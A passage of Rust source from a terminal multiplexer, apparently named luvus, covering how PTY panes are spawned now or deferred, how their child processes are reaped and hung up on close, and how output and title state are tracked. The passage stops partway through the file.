//! PTY pane lifecycle. Unix panes use one poll-driven descriptor actor for
//! ordered input and output; Windows keeps portable-pty's split reader/writer
//! backend. Child waiting is one process-wide event-driven reaper.

use std::ffi::OsString;
#[cfg(windows)]
use std::io::Read;
#[cfg(any(windows, test))]
use std::io::Write;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicU32, AtomicU64, Ordering};
#[cfg(all(test, unix))]
use std::sync::mpsc;
use std::sync::mpsc::Sender;
use std::sync::{Arc, Mutex};
use std::thread;

use anyhow::Result;
use portable_pty::{native_pty_system, CommandBuilder, MasterPty, PtySize};

use crate::event::AppEvent;
use crate::ids::PaneId;
use crate::terminal::appearance::PaneAppearance;
use crate::terminal::backend::TerminalRuntime;
use crate::terminal::keyboard::KeyboardProtocol;
use crate::terminal::kitty_graphics::GraphicsRuntime;
use crate::terminal::vt::{create_engine_with_graphics, VtEngine, VtEngineKind};

pub(crate) mod input;
mod io;
mod reaper;
pub(crate) use input::InputSender;
pub(crate) use reaper::spawn_helper_reaped;

/// Keep each pane's read working set small. Unix amortizes synchronization by
/// draining several of these chunks under one bounded engine lock.
const PTY_READ_BUFFER_BYTES: usize = 8 * 1024;

#[cfg(test)]
use reaper::child_poll_status;
use reaper::register_child_reaper;
#[cfg(all(test, unix))]
use reaper::CHILD_REAPER_STARTS;

fn terminate_spawned_child(child: &mut (dyn portable_pty::Child + Send + Sync)) {
    let _ = child.kill();
    let _ = child.wait();
}

pub(crate) enum InputAction {
    Bytes(Vec<u8>),
    /// One protocol-visible submit operation. The paste and its Enter are one
    /// queue item, so accepting the action cannot report half a submission.
    Submit {
        paste: Vec<u8>,
        settle: std::time::Duration,
    },
}

#[cfg(any(windows, test))]
fn write_input_action(writer: &mut dyn Write, action: InputAction) -> std::io::Result<()> {
    match action {
        InputAction::Bytes(bytes) => writer.write_all(&bytes)?,
        InputAction::Submit { paste, settle } => {
            if !paste.is_empty() {
                writer.write_all(&paste)?;
                writer.flush()?;
                if !settle.is_zero() {
                    std::thread::sleep(settle);
                }
            }
            writer.write_all(b"\r")?;
        }
    }
    writer.flush()
}

/// Pane keyboard modes that jointly determine PTY key encoding. DECCKM is
/// independent from the negotiated legacy/Kitty keyboard protocol.
#[derive(Clone, Copy, Debug, Default, Eq, PartialEq)]
pub struct KeyEncodingModes {
    pub application_cursor: bool,
    pub protocol: KeyboardProtocol,
}

impl KeyEncodingModes {
    pub(crate) fn from_engine(engine: &dyn VtEngine) -> Self {
        Self {
            application_cursor: engine.application_cursor(),
            protocol: engine.keyboard_protocol(),
        }
    }
}

/// A pane app's mouse-tracking state (all four DECSET-derived flags in one
/// read): whether it reports at all, whether it wants press-and-move (1002) or
/// any-motion (1003) events, and whether reports use the SGR encoding.
#[derive(Clone, Copy, Default)]
pub struct MouseModes {
    pub report: bool,
    pub drag: bool,
    pub motion: bool,
    pub sgr: bool,
    pub alternate_scroll: bool,
}

pub struct Pane {
    /// Stable application identity for operational lifecycle events. This is
    /// never derived from the child command or terminal contents.
    id: PaneId,
    pub engine: Arc<Mutex<dyn VtEngine>>,
    /// `None` until a deferred spawn's worker stores it (docs/82).
    master: Arc<Mutex<Option<Box<dyn MasterPty + Send>>>>,
    input_tx: InputSender,
    pub cwd: PathBuf,
    pub command: String,
    /// The shell's pid, for reading its live working directory and process
    /// tree. 0 means a deferred spawn has not finished yet — callers must
    /// treat that as "no process" rather than a real pid.
    pub child_pid: Arc<AtomicU32>,
    /// Stable metadata for this exact PTY lifetime. `None` while a deferred
    /// spawn is pending; assigned once after the PTY writer and root process are
    /// both ready, and never changed for moves or tab reordering.
    terminal_runtime: Arc<Mutex<Option<TerminalRuntime>>>,
    /// Monotonic content generation for this PTY lifetime. The reader advances
    /// it while holding the VT lock, so capture can return a revision that
    /// exactly matches the screen snapshot it serialized.
    content_revision: Arc<AtomicU64>,
    observed_title_generation: AtomicU64,
    /// The session title last announced to event subscribers, so a title that
    /// only animates its leading icon is not re-announced unchanged.
    published_title: Mutex<Option<String>>,
    #[cfg(windows)]
    history_maintenance_pending: AtomicBool,
    /// `PtyData` coalescing: set by the reader when it announces new output,
    /// cleared by the app loop when it consumes the event. While set, further
    /// reads skip the send — a saturated PTY (thousands of 8 KB reads/s) wakes
    /// the loop once per iteration instead of once per read (measured ~30% of
    /// a core of pure wakeup churn during a `yes` firehose).
    data_pending: Arc<AtomicBool>,
    /// Resume reports are coalesced separately from terminal output. `send`
    /// clears `data_pending` and must not drop a report that arrived while a
    /// wake was already armed.
    resume_pending: Arc<AtomicBool>,
    /// Set by the reaper once the child has been waited on. After that the OS may
    /// recycle its pid, so [`Drop`] must never signal it — it could hit an
    /// unrelated process.
    child_exited: Arc<AtomicBool>,
    /// The latest requested size, shared with the deferred spawn worker so a
    /// resize racing the spawn still lands.
    size: Arc<Mutex<(u16, u16)>>,
    /// Set by `Drop` so a close-before-spawn aborts the spawn worker.
    cancelled: Arc<AtomicBool>,
    resume: Arc<Mutex<crate::terminal::program_resume::ProgramResume>>,
}

impl Drop for Pane {
    /// Hang up the child, exactly like closing a terminal window.
    ///
    /// Without this the pane leaks everything it owns. Dropping `master` closes
    /// only luvus's own handle: the reader thread still holds a cloned PTY fd, so
    /// the child never sees EOF, so the reader never returns, so it keeps the
    /// engine `Arc` (and its whole scrollback grid) alive forever — and the
    /// writer thread with it, since the engine holds a clone of `input_tx`.
    /// Measured at 8 panes opened and closed: 8 orphaned shells and ~170 MB never
    /// reclaimed. It matters because the server deliberately outlives its windows,
    /// so a long session accumulates one leak per closed pane.
    ///
    /// Killing the child breaks the cycle: the reader hits EOF and exits, which
    /// releases the engine and the scrollback, and the last `input_tx` drop ends
    /// the writer.
    fn drop(&mut self) {
        // A deferred spawn that hasn't forked yet aborts in the worker; one
        // that has forked is killed by the worker's own post-fork check.
        self.cancelled.store(true, Ordering::SeqCst);
        self.input_tx.wake();
        // Remove any staged foreground-resume files that the launcher never
        // reached (for example cancellation before spawn or quitting `--local`
        // while a startup profile is waiting for input). Idempotent if already
        // unlinked by the launcher or close path.
        let cleanup = self
            .resume
            .lock()
            .map(|mut resume| resume.take_cleanup())
            .unwrap_or_default();
        if !cleanup.is_empty() {
            crate::terminal::program_resume::remove_resume_paths(&cleanup);
        }
        // Already reaped → the pid may belong to someone else now.
        if self.child_exited.load(Ordering::SeqCst) {
            return;
        }
        let pid = self.child_pid.load(Ordering::SeqCst);
        if pid == 0 {
            return;
        }
        // SIGHUP rather than SIGKILL: a shell hangs up its jobs and exits
        // cleanly, and a deliberately `nohup`ed process still survives — the
        // same contract as closing the terminal window.
        #[cfg(unix)]
        unsafe {
            libc::kill(pid as libc::pid_t, libc::SIGHUP);
        }
        // No signals on Windows; end the whole child tree instead.
        #[cfg(windows)]
        {
            let _ = crate::platform::no_window(
                std::process::Command::new("taskkill")
                    .args(["/PID", &pid.to_string(), "/T", "/F"])
                    .stdout(std::process::Stdio::null())
                    .stderr(std::process::Stdio::null()),
            )
            .spawn();
        }
    }
}

/// OSC 7501 store and OSC 0/2 title captured together.
#[derive(Default)]
pub(crate) struct HiddenTitleSnapshot {
    pub pending_status: Option<crate::terminal::program_status::ProgramStatusStore>,
    pub terminal_title: Option<String>,
    pub title_generation_changed: bool,
}

impl Pane {
    /// Spawn an interactive shell pane.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        shell: &str,
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let cmd = CommandBuilder::new(shell);
        Self::build(
            id,
            cols,
            rows,
            cwd,
            app_tx,
            initial,
            cmd,
            basename(shell),
            &[],
            history_budget_bytes,
            appearance,
            graphics,
        )
    }

    /// Spawn a shell pane whose shell starts by running a command (built by
    /// `platform::shell_run_then_interactive`) — a restored agent pane resumes
    /// its session on launch, no resume command typed at a visible prompt. The
    /// pane keeps the shell's label so snapshots stay consistent with `spawn`.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_shell_with(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        shell: &str,
        argv: &[String],
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let Some((program, args)) = argv.split_first() else {
            return Err(anyhow::anyhow!("empty shell command"));
        };
        let mut cmd = CommandBuilder::new(program);
        for a in args {
            cmd.arg(a);
        }
        Self::build(
            id,
            cols,
            rows,
            cwd,
            app_tx,
            initial,
            cmd,
            basename(shell),
            &[],
            history_budget_bytes,
            appearance,
            graphics,
        )
    }

    /// Spawn a pane running an explicit argv with extra environment — a module
    /// pane (docs/13 MOD-2). luvus's own identity vars always win over `env`.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_command(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        app_tx: Sender<AppEvent>,
        argv: &[String],
        env: &[(String, String)],
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let Some((program, args)) = argv.split_first() else {
            return Err(anyhow::anyhow!("empty module command"));
        };
        let mut cmd = CommandBuilder::new(program);
        for a in args {
            cmd.arg(a);
        }
        Self::build(
            id,
            cols,
            rows,
            cwd,
            app_tx,
            None,
            cmd,
            basename(program),
            env,
            history_budget_bytes,
            appearance,
            graphics,
        )
    }

    /// Spawn an interactive shell pane whose child process starts **after**
    /// this returns (docs/82): the pane exists (engine, input queue, writer)
    /// immediately, and a worker thread opens the PTY, forks the shell, and
    /// hands the writer over. `pane split` answers the CLI without paying the
    /// fork cost on the loop thread.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_deferred(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        fallback_cwds: &[PathBuf],
        app_tx: Sender<AppEvent>,
        shell: &str,
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Pane {
        let cmd = CommandBuilder::new(shell);
        Self::build_deferred(
            id,
            cols,
            rows,
            cwd,
            fallback_cwds,
            app_tx,
            None,
            cmd,
            basename(shell),
            &[],
            history_budget_bytes,
            appearance,
            graphics,
            None,
            None,
            &[],
            Vec::new(),
        )
    }

    /// Restore an interactive shell pane without making session loading wait
    /// for the operating system to allocate its PTY. The saved screen is
    /// replayed before this returns, so clients can render useful content while
    /// the shell starts in the background.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_restored(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        fallback_cwds: &[PathBuf],
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        shell: &str,
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Pane {
        let cmd = CommandBuilder::new(shell);
        Self::build_deferred(
            id,
            cols,
            rows,
            cwd,
            fallback_cwds,
            app_tx,
            initial,
            cmd,
            basename(shell),
            &[],
            history_budget_bytes,
            appearance,
            graphics,
            None,
            None,
            &[],
            Vec::new(),
        )
    }

    /// Deferred direct exec of a program-resume argv. The command is the PTY's
    /// first process, not text typed into a shell.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_program_deferred(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        fallback_cwds: &[PathBuf],
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        argv: &[String],
        fallback_shell: Option<&str>,
        fallback_argv: Option<&[String]>,
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let Some((program, args)) = argv.split_first() else {
            return Err(anyhow::anyhow!("empty resume command"));
        };
        #[cfg(windows)]
        let resolved = {
            // Read the same PATH, registry entries included, that the child gets.
            let base = CommandBuilder::new(program);
            let var = |name| base.get_env(name).unwrap_or_default().to_owned();
            direct_executable(program, &var("PATH"), &var("PATHEXT"))
                .and_then(|file| file.into_os_string().into_string().ok())
                .ok_or_else(|| anyhow::anyhow!("resume program is not a native executable"))?
        };
        #[cfg(windows)]
        let program = &resolved;
        let mut cmd = CommandBuilder::new(program);
        for arg in args {
            cmd.arg(arg);
        }
        let (fallback, fallback_label) =
            if let Some((command, label)) = command_from_argv(fallback_argv.unwrap_or(&[])) {
                (Some(command), Some(label))
            } else {
                (
                    fallback_shell
                        .filter(|shell| !shell.is_empty())
                        .map(CommandBuilder::new),
                    fallback_shell
                        .filter(|shell| !shell.is_empty())
                        .map(basename),
                )
            };
        Ok(Self::build_deferred(
            id,
            cols,
            rows,
            cwd,
            &[],
            app_tx,
            initial,
            cmd,
            basename(program),
            &[],
            history_budget_bytes,
            appearance,
            graphics,
            fallback,
            fallback_label,
            fallback_cwds,
            Vec::new(),
        ))
    }

    /// Deferred counterpart to [`Pane::spawn_shell_with`] for restoring a
    /// shell session (native-agent or OSC 7577 foreground resume) without
    /// blocking server startup.
    #[allow(clippy::too_many_arguments)]
    pub fn spawn_shell_with_deferred(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        fallback_cwds: &[PathBuf],
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        shell: &str,
        argv: &[String],
        extra_env: &[(String, String)],
        cleanup: Vec<PathBuf>,
        ordinary_fallback_cwds: Option<&[PathBuf]>,
        fallback_argv: Option<&[String]>,
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let Some((program, args)) = argv.split_first() else {
            crate::terminal::program_resume::remove_resume_paths(&cleanup);
            return Err(anyhow::anyhow!("empty shell command"));
        };
        let mut cmd = CommandBuilder::new(program);
        for arg in args {
            cmd.arg(arg);
        }
        let shell_cwds = ordinary_fallback_cwds.unwrap_or(&[]);
        let (fallback, fallback_label, fallback_shell_cwds) =
            if let Some((command, label)) = command_from_argv(fallback_argv.unwrap_or(&[])) {
                (Some(command), Some(label), shell_cwds)
            } else {
                match ordinary_fallback_cwds {
                    Some(cwds) if !shell.is_empty() => (
                        Some(CommandBuilder::new(shell)),
                        Some(basename(shell)),
                        cwds,
                    ),
                    _ => (None, None, &[][..]),
                }
            };
        Ok(Self::build_deferred(
            id,
            cols,
            rows,
            cwd,
            fallback_cwds,
            app_tx,
            initial,
            cmd,
            basename(shell),
            extra_env,
            history_budget_bytes,
            appearance,
            graphics,
            fallback,
            fallback_label,
            fallback_shell_cwds,
            cleanup,
        ))
    }

    #[allow(clippy::too_many_arguments)]
    fn build(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        mut cmd: CommandBuilder,
        command: String,
        extra_env: &[(String, String)],
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
    ) -> Result<Pane> {
        let pty_system = native_pty_system();
        let pair = pty_system.openpty(PtySize {
            rows: rows.max(1),
            cols: cols.max(1),
            pixel_width: 0,
            pixel_height: 0,
        })?;

        let resume = Arc::new(Mutex::new(
            crate::terminal::program_resume::ProgramResume::new(),
        ));
        let resume_token = resume
            .lock()
            .unwrap_or_else(|error| error.into_inner())
            .token()
            .to_string();
        let images = graphics.kitty_pipeline.enabled();
        apply_pane_env(&mut cmd, id, &cwd, extra_env, Some(&resume_token), images);
        let mut child = pair.slave.spawn_command(cmd)?;
        let child_pid = child
            .process_id()
            .expect("a spawned child always has a pid");
        let terminal_runtime = match TerminalRuntime::new(child_pid) {
            Ok(runtime) => runtime,
            Err(error) => {
                terminate_spawned_child(child.as_mut());
                return Err(anyhow::Error::msg(error));
            }
        };
        drop(pair.slave);

        // User input and terminal-generated responses share one ordered queue.
        // Unix wakes one poll-driven actor; Windows retains the split backend.
        let (input_tx, input_rx) = io::input_channel();
        input_tx.set_notice(id, app_tx.clone());
        let engine = create_engine_with_graphics(
            VtEngineKind::default(),
            cols,
            rows,
            input_tx.clone(),
            history_budget_bytes,
            appearance,
            graphics.clone(),
        );
        // Replay the saved screen so a restored pane shows its prior content.
        if let Some(screen) = initial {
            if let Ok(mut e) = engine.lock() {
                e.advance(screen.as_bytes());
            }
        }

        let data_pending = Arc::new(AtomicBool::new(false));
        let resume_pending = Arc::new(AtomicBool::new(false));
        let content_revision = Arc::new(AtomicU64::new(0));
        let cancelled = Arc::new(AtomicBool::new(false));
        if let Err(error) = io::start(
            id,
            pair.master.as_ref(),
            input_rx,
            engine.clone(),
            app_tx.clone(),
            data_pending.clone(),
            resume_pending.clone(),
            content_revision.clone(),
            cancelled.clone(),
            resume.clone(),
        ) {
            terminate_spawned_child(child.as_mut());
            return Err(error.into());
        }

        // Reap the child so we notice it exiting. The shared reaper sets the
        // exit flag *before* the event goes out, so by the time the loop closes
        // the pane (and drops it) `Drop` already knows not to signal a
        // possibly-recycled pid.
        let child_exited = Arc::new(AtomicBool::new(false));
        register_child_reaper(id, child, child_exited.clone(), app_tx);

        Ok(Pane {
            id,
            engine,
            child_pid: Arc::new(AtomicU32::new(child_pid)),
            terminal_runtime: Arc::new(Mutex::new(Some(terminal_runtime))),
            content_revision,
            observed_title_generation: AtomicU64::new(0),
            published_title: Mutex::new(None),
            #[cfg(windows)]
            history_maintenance_pending: AtomicBool::new(true),
            master: Arc::new(Mutex::new(Some(pair.master))),
            input_tx,
            cwd,
            command,
            data_pending,
            resume_pending,
            child_exited,
            size: Arc::new(Mutex::new((cols, rows))),
            cancelled,
            resume,
        })
    }

    /// The deferred half of `spawn_deferred` (docs/82). Returns a fully usable
    /// pane immediately; the fork happens on a worker thread. Failures there
    /// surface as `AppEvent::PtyExit(id)`, exactly like a child that died at
    /// startup, so no pane is left silently dead.
    #[allow(clippy::too_many_arguments)]
    fn build_deferred(
        id: PaneId,
        cols: u16,
        rows: u16,
        cwd: PathBuf,
        fallback_cwds: &[PathBuf],
        app_tx: Sender<AppEvent>,
        initial: Option<&str>,
        cmd: CommandBuilder,
        command: String,
        extra_env: &[(String, String)],
        history_budget_bytes: usize,
        appearance: PaneAppearance,
        graphics: &GraphicsRuntime,
        fallback: Option<CommandBuilder>,
        fallback_label: Option<String>,
        fallback_shell_cwds: &[PathBuf],
        cleanup_on_failure: Vec<PathBuf>,
    ) -> Pane {
        // Everything a caller can observe before the child exists: the engine
        // (pane.read, detection, rendering) and the input queue.
        let (input_tx, input_rx) = io::input_channel();
        input_tx.set_notice(id, app_tx.clone());
        let engine = create_engine_with_graphics(
            VtEngineKind::default(),
            cols,
            rows,
            input_tx.clone(),
            history_budget_bytes,
            appearance,
            graphics.clone(),
        );
        if let Some(screen) = initial {
            if let Ok(mut engine) = engine.lock() {
                engine.advance(screen.as_bytes());
            }
        }

        let child_pid = Arc::new(AtomicU32::new(0));
        let terminal_runtime: Arc<Mutex<Option<TerminalRuntime>>> = Arc::new(Mutex::new(None));
        let master: Arc<Mutex<Option<Box<dyn MasterPty + Send>>>> = Arc::new(Mutex::new(None));
        let data_pending = Arc::new(AtomicBool::new(false));
        let resume_pending = Arc::new(AtomicBool::new(false));
        let content_revision = Arc::new(AtomicU64::new(0));
        let child_exited = Arc::new(AtomicBool::new(false));
        let size = Arc::new(Mutex::new((cols, rows)));
        let cancelled = Arc::new(AtomicBool::new(false));
        let resume = Arc::new(Mutex::new(
            crate::terminal::program_resume::ProgramResume::new(),
        ));
        let resume_token = resume
            .lock()
            .unwrap_or_else(|error| error.into_inner())
            .token()
            .to_string();
        if !cleanup_on_failure.is_empty() {
            if let Ok(mut state) = resume.lock() {
                state.track_cleanup(cleanup_on_failure.clone());
            }
        }

        let worker = {
            let (
                engine,
                child_pid,
                terminal_runtime,
                master,
                data_pending,
                resume_pending,
                content_revision,
                child_exited,
                size,
                cancelled,
                resume,
            ) = (
                engine.clone(),
                child_pid.clone(),
                terminal_runtime.clone(),
                master.clone(),
                data_pending.clone(),
                resume_pending.clone(),
                content_revision.clone(),
                child_exited.clone(),
                size.clone(),
                cancelled.clone(),
                resume.clone(),
            );
            let tx = app_tx.clone();
            // Owned copies for the 'static worker thread.
            let worker_cwd = cwd.clone();
            let worker_fallback_cwds = fallback_cwds.to_vec();
            let worker_fallback_shell_cwds = fallback_shell_cwds.to_vec();
            let worker_env = extra_env.to_vec();
            let images = graphics.kitty_pipeline.enabled();
            let cleanup_on_failure = cleanup_on_failure.clone();
            let launched_label = command.clone();
            thread::spawn(move || {
                let fail = || {
                    crate::terminal::program_resume::remove_resume_paths(&cleanup_on_failure);
                    let _ = tx.send(AppEvent::PtyExit(id));
                };

                let (cols, rows) = *size.lock().unwrap_or_else(|p| p.into_inner());
                let pty_system = native_pty_system();
                let pair = match pty_system.openpty(PtySize {
                    rows: rows.max(1),
                    cols: cols.max(1),
                    pixel_width: 0,
                    pixel_height: 0,
                }) {
                    Ok(pair) => pair,
                    Err(_) => return fail(),
                };
                // Closed before the fork: abort without creating the child.
                if cancelled.load(Ordering::SeqCst) {
                    crate::terminal::program_resume::remove_resume_paths(&cleanup_on_failure);
                    return;
                }
                let directories: Vec<PathBuf> = std::iter::once(worker_cwd.clone())
                    .chain(worker_fallback_cwds)
                    .filter(|candidate| candidate.is_dir())
                    .collect();
                let try_spawn =
                    |command: &CommandBuilder, dirs: &[PathBuf], env: &[(String, String)]| {
                        for candidate in dirs {
                            let mut candidate_cmd = command.clone();
                            apply_pane_env(
                                &mut candidate_cmd,
                                id,
                                candidate,
                                env,
                                Some(&resume_token),
                                images,
                            );
                            if let Ok(child) = pair.slave.spawn_command(candidate_cmd) {
                                return Some((child, candidate.clone()));
                            }
                        }
                        None
                    };
                // A resumed command that fails to spawn (or whose selected
                // directory vanished before spawn) may be replaced by an
                // ordinary shell using the normal restore directories. A
                // program that starts and later exits, including with status
                // 126 or 127, is not a spawn failure.
                let mut used_fallback = false;
                let spawned = if let Some(found) = try_spawn(&cmd, &directories, &worker_env) {
                    Some(found)
                } else if let Some(fallback_cmd) = fallback.as_ref() {
                    used_fallback = true;
                    crate::terminal::program_resume::remove_resume_paths(&cleanup_on_failure);
                    // The pane's own directories come first. The failed
                    // program may have reported an unrelated one.
                    let mut fallback_dirs: Vec<PathBuf> = Vec::new();
                    for candidate in worker_fallback_shell_cwds.into_iter().chain(directories) {
                        if candidate.is_dir() && !fallback_dirs.contains(&candidate) {
                            fallback_dirs.push(candidate);
                        }
                    }
                    try_spawn(fallback_cmd, &fallback_dirs, &[])
                } else {
                    None
                };
                let Some((mut child, spawned_cwd)) = spawned else {
                    return fail();
                };
                let Some(pid) = child.process_id() else {
                    terminate_spawned_child(child.as_mut());
                    return fail();
                };
                let runtime = match TerminalRuntime::new(pid) {
                    Ok(runtime) => runtime,
                    Err(_) => {
                        terminate_spawned_child(child.as_mut());
                        return fail();
                    }
                };
                drop(pair.slave);
                // Publish the pid *before* the cancellation check: a concurrent
                // `Drop` then either sees the pid and signals it, or sees 0 — in
                // which case its `cancelled` store precedes this load and the
                // hangup below runs. Checking first would let `Drop` read 0,
                // return, and leave the child running with no owner.
                child_pid.store(pid, Ordering::SeqCst);
                // Closed between fork and handoff: hang up the fresh child and
                // reap it ourselves, since no reaper thread will be spawned.
                if cancelled.load(Ordering::SeqCst) {
                    #[cfg(unix)]
                    unsafe {
                        libc::kill(pid as libc::pid_t, libc::SIGHUP);
                    }
                    #[cfg(windows)]
                    {
                        let _ = crate::platform::no_window(
                            std::process::Command::new("taskkill")
                                .args(["/PID", &pid.to_string(), "/T", "/F"])
                                .stdout(std::process::Stdio::null())
                                .stderr(std::process::Stdio::null()),
                        )
                        .spawn();
                    }
                    let mut child = child;
                    let _ = child.wait();
                    child_exited.store(true, Ordering::SeqCst);
                    return;
                }

                // A resize raced the spawn: re-apply the latest size.
                let latest = *size.lock().unwrap_or_else(|p| p.into_inner());
                if latest != (cols, rows) {
                    let _ = pair.master.resize(PtySize {
                        rows: latest.1.max(1),
                        cols: latest.0.max(1),
                        pixel_width: 0,
                        pixel_height: 0,
                    });
                }

                if io::start(
                    id,
                    pair.master.as_ref(),
                    input_rx,
                    engine,
                    tx.clone(),
                    data_pending,
                    resume_pending,
                    content_revision,
                    cancelled.clone(),
                    resume,
                )
                .is_err()
                {
                    terminate_spawned_child(child.as_mut());
                    child_exited.store(true, Ordering::SeqCst);
                    return fail();
                }
                *master.lock().unwrap_or_else(|p| p.into_inner()) = Some(pair.master);
                let ready_tx = tx.clone();
                *terminal_runtime
                    .lock()
                    .unwrap_or_else(|poisoned| poisoned.into_inner()) = Some(runtime);
                let launched_command = if used_fallback {
                    fallback_label
                } else {
                    Some(launched_label)
                };
                let _ = ready_tx.send(AppEvent::PtyReady {
                    id,
                    cwd: spawned_cwd,
                    launched_command,
                    used_fallback,
                });
                // A fast child must not publish its reaped status before the
                // app registers this deferred pane's backend identity.
                register_child_reaper(id, child, child_exited, tx.clone());
            })
        };
        drop(worker);

        Pane {
            id,
            engine,
            child_pid,
            terminal_runtime,
            content_revision,
            observed_title_generation: AtomicU64::new(0),
            published_title: Mutex::new(None),
            #[cfg(windows)]
            history_maintenance_pending: AtomicBool::new(true),
            master,
            input_tx,
            cwd,
            command,
            data_pending,
            resume_pending,
            child_exited,
            size,
            cancelled,
            resume,
        }
    }

    /// Consume the pending-output flag (the loop's re-arm cadence). Returns
    /// whether it was set — i.e. output arrived since the last re-arm, so the
    /// caller may owe one more render for the tail of a burst.
    pub(crate) fn resume(&self) -> &Mutex<crate::terminal::program_resume::ProgramResume> {
        &self.resume
    }

    pub(crate) fn take_resume_pending(&self) -> bool {
        self.resume_pending
            .swap(false, std::sync::atomic::Ordering::AcqRel)
    }

    #[cfg(test)]
    pub(crate) fn ingest_resume_for_test(&self, bytes: &[u8]) -> bool {
        crate::terminal::program_resume::ingest_and_arm(&self.resume, &self.resume_pending, bytes)
    }

    pub fn take_data_pending(&self) -> bool {
        let pending = self
            .data_pending
            .swap(false, std::sync::atomic::Ordering::AcqRel);
        // Unix compacts on a bounded deadline in its existing descriptor
        // actor. Doing it here would repeatedly pack and re-inflate rows while
        // one large output stream is still being consumed. The blocking
        // Windows reader has no such event-loop deadline, so retain its
        // coalesced app-boundary maintenance.
        #[cfg(windows)]
        if pending || self.history_maintenance_pending.load(Ordering::Acquire) {
            if let Ok(mut engine) = self.engine.lock() {
                let more =
                    engine.finish_output_batch_step() || engine.history_maintenance_pending();
                self.history_maintenance_pending
                    .store(more, Ordering::Release);
            }
        }
        pending
    }

    /// Observe whether output is waiting for a coalescing boundary without
    /// consuming it. The server uses this to arm the 100 ms fallback only while
    /// a pane actually has pending bytes, instead of waking forever when idle.
    pub fn has_data_pending(&self) -> bool {
        #[cfg(windows)]
        if self.history_maintenance_pending.load(Ordering::Acquire) {
            return true;
        }
        self.data_pending.load(std::sync::atomic::Ordering::Acquire)
    }

    pub(crate) fn has_history_maintenance(&self) -> bool {
        #[cfg(windows)]
        {
            self.history_maintenance_pending.load(Ordering::Acquire)
        }
        #[cfg(not(windows))]
        {
            false
        }
    }

    /// Take OSC 7501 and its OSC 0/2 fallback under the same lock as advance().
    /// Detection must resolve the title even when only agent identity changed.
    pub(crate) fn take_title_snapshot(
        &self,
        observe_title: bool,
        force: bool,
    ) -> HiddenTitleSnapshot {
        if !observe_title && !self.input_tx.program_status_pending() {
            return HiddenTitleSnapshot::default();
        }
        let Ok(engine) = self.engine.lock() else {
            return HiddenTitleSnapshot::default();
        };
        let pending_status = if self.input_tx.program_status_pending() {
            engine
                .program_status()
                .and_then(|status| status.take_pending())
        } else {
            None
        };
        let title_generation_changed = observe_title && {
            let generation = engine.title_generation();
            self.observed_title_generation
                .swap(generation, Ordering::AcqRel)
                != generation
        };
        let terminal_title =
            if observe_title && (force || title_generation_changed || pending_status.is_some()) {
                engine.title()
            } else {
                None
            };
        HiddenTitleSnapshot {
            pending_status,
            terminal_title,
            title_generation_changed,
        }
    }

    /// Record `title` as the session title announced to event subscribers.
    /// Returns whether it differs from the last one announced.
    pub(crate) fn note_published_title(&self, title: &Option<String>) -> bool {
        let Ok(mut published) = self.published_title.lock() else {
            return true;
        };
        if *published == *title {
            return false;
        }
        published.clone_from(title);
        true
    }

    pub(crate) fn take_pending_clipboard(&self) -> Option<String> {
        self.engine.lock().ok()?.take_pending_clipboard()
    }

    pub(crate) fn take_pending_program_status(
        &self,
    ) -> Option<crate::terminal::program_status::ProgramStatusStore> {
        // Called on every output wake; skip the engine lock unless a report,
        // reset, or prompt marker actually changed the records.
        if !self.input_tx.program_status_pending() {
            return None;
        }
        self.engine.lock().ok()?.program_status()?.take_pending()
    }

    pub(crate) fn program_status_revision(&self) -> u64 {
        self.engine
            .lock()
            .ok()
            .and_then(|engine| engine.program_status())
            .map(|status| status.revision())
            .unwrap_or(0)
    }

    pub(crate) fn program_status_revision_before(&self, clock: std::time::Duration) -> Option<u64> {
        self.engine
            .lock()
            .ok()?
            .program_status()?
            .revision_before(clock)
    }

    pub(crate) fn program_status_process_exited_through(&self, boundary: u64) {
        if let Some(status) = self
            .engine
            .lock()
            .ok()
            .and_then(|engine| engine.program_status())
        {
            status.process_exited_through(boundary);
        }
    }

    pub(crate) fn program_status_process_exited(&self) {
        if let Some(status) = self
            .engine
            .lock()
            .ok()
            .and_then(|engine| engine.program_status())
        {
            status.process_exited();
        }
    }

    /// Swap in a test engine together with the sender it reports through.
    #[cfg(test)]
    pub(crate) fn replace_engine_for_test(
        &mut self,
        engine: Arc<Mutex<dyn crate::terminal::vt::VtEngine>>,
    ) {
        if let Some(sender) = engine.lock().unwrap().response_sender_for_test() {
            self.input_tx = sender;
        }
        self.engine = engine;
    }

    #[cfg(test)]
